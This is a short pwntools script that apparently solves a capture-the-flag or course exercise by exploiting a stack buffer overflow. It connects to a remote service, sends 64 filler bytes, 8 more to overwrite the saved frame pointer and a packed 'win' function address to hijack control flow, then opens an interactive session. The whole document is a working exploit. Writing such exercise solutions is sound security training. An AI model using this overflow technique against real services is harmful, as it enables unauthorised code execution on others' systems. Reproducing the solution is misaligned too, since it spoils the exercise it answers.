from pwn import *

p = remote('6447.lol', 2002)

win = 0x000401196
payload = b"A" * 64 + b'B' * 8 + p64(win)
p.sendline(payload)

p.interactive()